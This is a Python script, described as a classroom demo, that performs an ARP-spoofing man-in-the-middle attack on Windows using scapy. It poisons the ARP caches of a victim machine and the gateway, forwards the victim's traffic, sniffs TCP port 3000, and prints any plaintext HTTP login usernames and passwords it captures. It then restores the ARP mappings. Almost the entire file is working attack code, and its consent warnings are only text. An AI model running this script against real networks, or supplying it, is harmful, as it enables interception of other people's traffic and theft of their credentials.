#!/usr/bin/env python3
"""
Classroom ARP-spoofing MITM demo (Windows).

Use ONLY on a private network you own or have explicit written permission
to test, against a machine that has consented to the demo. Do not run this
against networks or devices you do not control.

Requirements:
  - Run as Administrator (ARP injection, packet capture, and netsh both need it)
  - Npcap installed with "WinPcap API-compatible Mode" checked
  - pip install scapy

Interface selection:
  By default the script auto-picks a physical WiFi/wireless adapter whose
  IPv4 address is on the same /24 as the victim IP, explicitly skipping
  virtual adapters (VirtualBox/VMware, VPN, Bluetooth, loopback, generic
  "miniport" entries). Use --iface to force a specific adapter by its
  friendly name (e.g. "Wi-Fi") or its driver description (e.g.
  "Intel(R) Wi-Fi 6 AX201 160MHz") if auto-detection ever picks wrong.
  The selected interface's name, description, and IP are always printed
  before any ARP traffic is sent.

Usage:
  python sniff.py <victim_lan_ip> <gateway_lan_ip> [--iface "Wi-Fi"]
  python sniff.py <victim_lan_ip> <gateway_lan_ip> --dry-run   # preview only, sends nothing

What it does:
  1. Selects a network interface (auto-detected or via --iface) and passes
     it explicitly to every ARP/sniff call, so MAC resolution, spoofing,
     and sniffing all happen on the same real adapter instead of scapy's
     own routing-table guess.
  2. Resolves the victim's and gateway's MAC addresses.
  3. Enables IP forwarding on that interface so the victim's traffic keeps
     flowing to the internet while it's being routed through us.
  4. Continuously sends spoofed ARP replies to the victim ("the gateway is
     at my MAC") and to the gateway ("the victim is at my MAC"), so traffic
     between them passes through this machine.
  5. Sniffs traffic to/from the victim on TCP port 3000 and tries to parse
     it as an HTTP POST login. If the bytes on port 3000 don't parse as
     HTTP (e.g. they're an encrypted VPN tunnel payload), it prints the raw
     hex instead, labeled "non-HTTP or encrypted data".
  6. On Ctrl+C, restores the real ARP mappings on both hosts and disables
     IP forwarding again, so the victim's connection is left working.
"""

import argparse
import ctypes
import ipaddress
import re
import subprocess
import sys
import threading
import time
from datetime import datetime
from urllib.parse import parse_qs

from scapy.all import ARP, TCP, Ether, Raw, get_if_hwaddr, sendp, sniff, srp1
from scapy.arch.windows import get_windows_if_list

PORT = 3000
SPOOF_INTERVAL = 2  # seconds between re-sent spoofed ARP replies

HTTP_REQUEST_RE = re.compile(r"^(GET|POST|PUT|DELETE|HEAD|OPTIONS|PATCH) \S+ HTTP/\d\.\d")
HTTP_RESPONSE_RE = re.compile(r"^HTTP/\d\.\d \d{3}")

# Adapter descriptions/names containing these are never auto-selected.
EXCLUDE_KEYWORDS = ("virtualbox", "virtual adapter", "loopback", "vpn", "bluetooth", "miniport")
# Preferred: looks like an actual WiFi/wireless adapter.
PREFER_KEYWORDS = ("wi-fi", "wifi", "wireless", "802.11")
# Fallback: common WiFi chipset vendors, only used if no PREFER_KEYWORDS match.
FALLBACK_VENDOR_KEYWORDS = ("intel", "realtek", "broadcom", "qualcomm", "atheros")
# Windows exposes internal protocol-stack layers (WFP filters, NDIS lightweight
# filters, QoS Scheduler, Npcap's own packet driver, virtual WiFi filter driver)
# as separate pseudo-interfaces that repeat the physical adapter's description
# as a substring. These are never a real capturable adapter.
SUBLAYER_KEYWORDS = (
    "wfp", "ndis", "filter", "qos", "npcap", "virtual wifi",
    "native wifi", "scheduler", "miniport", "light-weight",
)
# Unicode bidi/RTL control marks (e.g. U+200F around Arabic-localized adapter
# names) that are invisible in a terminal but break exact string comparison.
_BIDI_CODEPOINTS = (0x200E, 0x200F, 0x202A, 0x202B, 0x202C, 0x202D, 0x202E, 0x2066, 0x2067, 0x2068, 0x2069)
BIDI_CONTROL_RE = re.compile("[" + "".join(chr(cp) for cp in _BIDI_CODEPOINTS) + "]")


def clean_text(s):
    return BIDI_CONTROL_RE.sub("", s or "")


stop_event = threading.Event()


def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False


def iface_label(candidate):
    name = clean_text(candidate.get("name"))
    desc = clean_text(candidate.get("description"))
    return f"name={name!r} description={desc!r}"


def iface_line(candidate):
    ips = ", ".join(str(a) for a in iface_ipv4s(candidate)) or "no IPv4"
    return f"{iface_label(candidate)} ips=[{ips}]"


def iface_ipv4s(candidate):
    raw = candidate.get("ips") or candidate.get("ip") or []
    if isinstance(raw, str):
        raw = [raw]
    result = []
    for ip in raw:
        try:
            result.append(ipaddress.IPv4Address(ip))
        except ValueError:
            continue
    return result


def in_same_24(addr, target_ip):
    network = ipaddress.ip_network(f"{target_ip}/24", strict=False)
    return addr in network


def print_all_interfaces():
    for c in get_windows_if_list():
        print(f"    {iface_line(c)}")


def find_iface_by_hint(hint):
    """Resolve --iface. Exact match (bidi-stripped, case-insensitive) wins outright;
    only falls back to substring matching (excluding internal sub-layer pseudo-adapters)
    if no exact match exists."""
    hint_clean = clean_text(hint).strip().lower()
    candidates = get_windows_if_list()

    exact = [
        c
        for c in candidates
        if clean_text(c.get("name")).strip().lower() == hint_clean
        or clean_text(c.get("description")).strip().lower() == hint_clean
    ]
    if exact:
        return exact

    substring_matches = []
    for c in candidates:
        text = f"{clean_text(c.get('name'))} {clean_text(c.get('description'))}".lower()
        if any(bad in text for bad in SUBLAYER_KEYWORDS):
            continue
        if hint_clean in text:
            substring_matches.append(c)
    return substring_matches


def auto_select_iface(victim_ip):
    ranked = []
    for c in get_windows_if_list():
        text = f"{c.get('name', '')} {c.get('description', '')}".lower()
        if any(bad in text for bad in EXCLUDE_KEYWORDS):
            continue
        if any(good in text for good in PREFER_KEYWORDS):
            rank = 0
        elif any(vendor in text for vendor in FALLBACK_VENDOR_KEYWORDS):
            rank = 1
        else:
            rank = 2
        ranked.append((rank, c))
    ranked.sort(key=lambda pair: pair[0])

    for _, c in ranked:
        if any(in_same_24(addr, victim_ip) for addr in iface_ipv4s(c)):
            return c
    return None


def get_mac(ip, iface, retries=5, timeout=1):
    """Resolve ip's MAC via an explicit ARP request on iface (no routing-table guessing)."""
    request = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=1, pdst=ip)
    for _ in range(retries):
        reply = srp1(request, iface=iface, timeout=timeout, verbose=False)
        if reply is not None and reply.haslayer(ARP):
            return reply[ARP].hwsrc
    return None


def set_ip_forwarding(iface_name, enabled):
    state = "enabled" if enabled else "disabled"
    try:
        subprocess.run(
            ["netsh", "interface", "ipv4", "set", "interface", iface_name, f"forwarding={state}"],
            check=True,
            capture_output=True,
        )
        return True
    except (subprocess.CalledProcessError, OSError) as e:
        detail = e.stderr.decode(errors="ignore").strip() if getattr(e, "stderr", None) else str(e)
        print(f"WARNING: could not set forwarding={state} on '{iface_name}': {detail}")
        return False


def spoof(target_ip, target_mac, impersonate_ip, attacker_mac, iface):
    pkt = Ether(dst=target_mac, src=attacker_mac) / ARP(
        op=2, pdst=target_ip, hwdst=target_mac, psrc=impersonate_ip, hwsrc=attacker_mac
    )
    sendp(pkt, iface=iface, verbose=False)


def restore(target_ip, target_mac, real_ip, real_mac, attacker_mac, iface):
    pkt = Ether(dst=target_mac, src=attacker_mac) / ARP(
        op=2, pdst=target_ip, hwdst=target_mac, psrc=real_ip, hwsrc=real_mac
    )
    sendp(pkt, iface=iface, count=5, verbose=False)


def spoof_loop(victim_ip, victim_mac, gateway_ip, gateway_mac, attacker_mac, iface):
    while not stop_event.is_set():
        spoof(victim_ip, victim_mac, gateway_ip, attacker_mac, iface)   # tell victim: "I am the gateway"
        spoof(gateway_ip, gateway_mac, victim_ip, attacker_mac, iface)  # tell gateway: "I am the victim"
        stop_event.wait(SPOOF_INTERVAL)


def try_parse_http(raw_bytes):
    """Return decoded text if raw_bytes looks like a real HTTP message, else None."""
    try:
        text = raw_bytes.decode("utf-8")
    except UnicodeDecodeError:
        return None
    first_line = text.split("\r\n", 1)[0]
    if HTTP_REQUEST_RE.match(first_line) or HTTP_RESPONSE_RE.match(first_line):
        return text
    return None


def handle_packet(pkt):
    if not (pkt.haslayer(TCP) and pkt.haslayer(Raw)):
        return

    raw = bytes(pkt[Raw].load)
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    http_text = try_parse_http(raw)

    if http_text is None:
        preview = raw[:128].hex()
        print(f"[{ts}] non-HTTP or encrypted data ({len(raw)} bytes): {preview}")
        return

    if http_text.startswith("POST") and "\r\n\r\n" in http_text:
        body = http_text.split("\r\n\r\n", 1)[1]
        fields = parse_qs(body)
        username = fields.get("username", [None])[0]
        password = fields.get("password", [None])[0]
        if username or password:
            print(f"[{ts}] CAPTURED PLAINTEXT LOGIN username={username} password={password}")
            return

    first_line = http_text.split("\r\n", 1)[0]
    print(f"[{ts}] plaintext HTTP: {first_line}")


def cleanup(victim_ip, victim_mac, gateway_ip, gateway_mac, attacker_mac, iface_name, scapy_iface, spoof_thread=None):
    print("\n[*] Stopping ARP spoofing and restoring real ARP mappings...")
    stop_event.set()
    if spoof_thread is not None:
        spoof_thread.join(timeout=SPOOF_INTERVAL + 2)

    try:
        restore(victim_ip, victim_mac, gateway_ip, gateway_mac, attacker_mac, scapy_iface)
        restore(gateway_ip, gateway_mac, victim_ip, victim_mac, attacker_mac, scapy_iface)
        time.sleep(1)
    except Exception as e:
        print(f"WARNING: failed to fully restore ARP mappings: {e}")

    print("[*] Disabling IP forwarding...")
    try:
        set_ip_forwarding(iface_name, False)
    except Exception as e:
        print(f"WARNING: failed to disable IP forwarding: {e}")

    print("[*] Cleanup complete. The victim's connection should be back to normal.")
    print("    (If it still looks wrong, have the victim machine run 'arp -d *'.)")


def dry_run(selected, victim_ip, gateway_ip):
    attacker_mac = "AA:AA:AA:AA:AA:AA"
    victim_mac = "BB:BB:BB:BB:BB:BB"
    gateway_mac = "CC:CC:CC:CC:CC:CC"
    # Display-only: the real run uses selected["name"] unstripped for netsh/scapy,
    # since that's the literal identifier Windows registered.
    iface_name = clean_text(selected.get("name"))

    print("=" * 70)
    print(" DRY RUN — no packets sent, no ARP/forwarding changes made")
    print("=" * 70)
    print("[*] Placeholder MACs shown below; a real run resolves these via ARP.")
    print(f"    Attacker MAC : {attacker_mac}")
    print(f"    Victim  {victim_ip:15s} -> {victim_mac}")
    print(f"    Gateway {gateway_ip:15s} -> {gateway_mac}")
    print()
    print(f'[dry-run] Would run: netsh interface ipv4 set interface "{iface_name}" forwarding=enabled')
    print()
    print(f"[dry-run] Would send these spoofed ARP replies every {SPOOF_INTERVAL}s until Ctrl+C:")
    print(
        f"    ARP is-at -> dst_ip={victim_ip:15s} dst_mac={victim_mac}  "
        f"claims src_ip={gateway_ip:15s} is-at src_mac={attacker_mac}"
        "   (tells VICTIM: gateway is at attacker's MAC)"
    )
    print(
        f"    ARP is-at -> dst_ip={gateway_ip:15s} dst_mac={gateway_mac}  "
        f"claims src_ip={victim_ip:15s} is-at src_mac={attacker_mac}"
        "   (tells GATEWAY: victim is at attacker's MAC)"
    )
    print()
    print(f"[dry-run] Would sniff with BPF filter: tcp port {PORT} and host {victim_ip}")
    print()
    print("[dry-run] On Ctrl+C, would send these restoring ARP replies:")
    print(
        f"    ARP is-at -> dst_ip={victim_ip:15s} dst_mac={victim_mac}  "
        f"restores src_ip={gateway_ip:15s} is-at src_mac={gateway_mac}"
    )
    print(
        f"    ARP is-at -> dst_ip={gateway_ip:15s} dst_mac={gateway_mac}  "
        f"restores src_ip={victim_ip:15s} is-at src_mac={victim_mac}"
    )
    print()
    print(f'[dry-run] Would run: netsh interface ipv4 set interface "{iface_name}" forwarding=disabled')
    print()
    print("[dry-run] No admin privileges, ARP traffic, or netsh changes were used for this preview.")


def main():
    parser = argparse.ArgumentParser(
        description="Classroom ARP-spoofing MITM demo. Authorized/consented private networks only."
    )
    parser.add_argument("victim_ip", help="LAN IP address of the victim/demo machine")
    parser.add_argument("gateway_ip", help="LAN IP address of the router/gateway")
    parser.add_argument(
        "--iface",
        help='Force a specific adapter: match by friendly name (e.g. "Wi-Fi") or driver '
        'description (e.g. "Intel(R) Wi-Fi 6 AX201 160MHz"). Overrides auto-detection.',
    )
    parser.add_argument(
        "--dry-run",
        action="store_true",
        help="Print what ARP spoofing and cleanup would do, without sending any packets or changing network settings",
    )
    args = parser.parse_args()

    if args.iface:
        matches = find_iface_by_hint(args.iface)
        if not matches:
            print(f'ERROR: no network interface matches --iface "{args.iface}". Known interfaces:')
            print_all_interfaces()
            sys.exit(1)
        if len(matches) > 1:
            print(f'ERROR: --iface "{args.iface}" matches multiple interfaces, be more specific:')
            for c in matches:
                print(f"    {iface_line(c)}")
            sys.exit(1)
        selected = matches[0]
        addrs = iface_ipv4s(selected)
        if not any(in_same_24(a, args.victim_ip) for a in addrs):
            shown = ", ".join(str(a) for a in addrs) or "none"
            print(
                f"WARNING: interface ({iface_label(selected)}) has IPv4 address(es) [{shown}], which "
                f"doesn't look like victim {args.victim_ip}'s /24 subnet. Continuing anyway since "
                "--iface was explicit, but MAC resolution may fail."
            )
    else:
        selected = auto_select_iface(args.victim_ip)
        if selected is None:
            print(
                f"ERROR: could not auto-select a physical network interface on the same /24 subnet "
                f"as victim {args.victim_ip}. Pick one explicitly with --iface. Known interfaces:"
            )
            print_all_interfaces()
            sys.exit(1)

    iface_ips = [str(a) for a in iface_ipv4s(selected)]
    print("=" * 70)
    print(" CLASSROOM ARP-SPOOFING MITM DEMO")
    print(" Use only on a private network you own, with participants' consent.")
    print("=" * 70)
    print(f"[*] Selected interface : {clean_text(selected.get('name'))}")
    print(f"    Description        : {clean_text(selected.get('description'))}")
    print(f"    IPv4 address(es)   : {', '.join(iface_ips) if iface_ips else '(none found)'}")

    try:
        victim_addr = ipaddress.IPv4Address(args.victim_ip)
    except ValueError:
        victim_addr = None
    if victim_addr is not None and victim_addr in iface_ipv4s(selected):
        print(
            "ERROR: Victim IP matches this machine's own IP — ARP spoofing requires a "
            "SEPARATE physical device as the victim, not this machine itself."
        )
        sys.exit(1)

    if args.dry_run:
        dry_run(selected, args.victim_ip, args.gateway_ip)
        return

    if not is_admin():
        print("ERROR: this script performs ARP spoofing and packet capture; run it as Administrator.")
        sys.exit(1)

    # Plain friendly-name string: send()/sniff()/srp1() all resolve this themselves,
    # so every network op below uses the exact same interface, no guessing involved.
    scapy_iface = selected.get("name")
    iface_name = scapy_iface

    print("[*] Resolving MAC addresses (victim and gateway must be online)...")

    victim_mac = get_mac(args.victim_ip, scapy_iface)
    if not victim_mac:
        print(f"ERROR: could not resolve MAC address for victim {args.victim_ip}.")
        print(f"    (ARP request was sent on interface: {scapy_iface})")
        sys.exit(1)

    gateway_mac = get_mac(args.gateway_ip, scapy_iface)
    if not gateway_mac:
        print(f"ERROR: could not resolve MAC address for gateway {args.gateway_ip}.")
        print(f"    (ARP request was sent on interface: {scapy_iface})")
        sys.exit(1)

    try:
        my_mac = get_if_hwaddr(scapy_iface)
    except Exception:
        my_mac = selected.get("mac", "unknown")

    print(f"[*] Attacker MAC : {my_mac}")
    print(f"[*] Victim  {args.victim_ip:15s} -> {victim_mac}")
    print(f"[*] Gateway {args.gateway_ip:15s} -> {gateway_mac}")

    spoof_thread = None
    try:
        print("[*] Enabling IP forwarding so the victim's internet keeps working...")
        set_ip_forwarding(iface_name, True)

        spoof_thread = threading.Thread(
            target=spoof_loop,
            args=(args.victim_ip, victim_mac, args.gateway_ip, gateway_mac, my_mac, scapy_iface),
            daemon=True,
        )
        spoof_thread.start()

        print("[*] ARP spoofing started; victim traffic should now route through this machine.")
        print(f"[*] Sniffing traffic to/from {args.victim_ip} on port {PORT}... (Ctrl+C to stop)\n")

        bpf_filter = f"tcp port {PORT} and host {args.victim_ip}"
        sniff(filter=bpf_filter, prn=handle_packet, store=False, iface=scapy_iface)
    except KeyboardInterrupt:
        pass
    finally:
        cleanup(args.victim_ip, victim_mac, args.gateway_ip, gateway_mac, my_mac, iface_name, scapy_iface, spoof_thread)


if __name__ == "__main__":
    main()
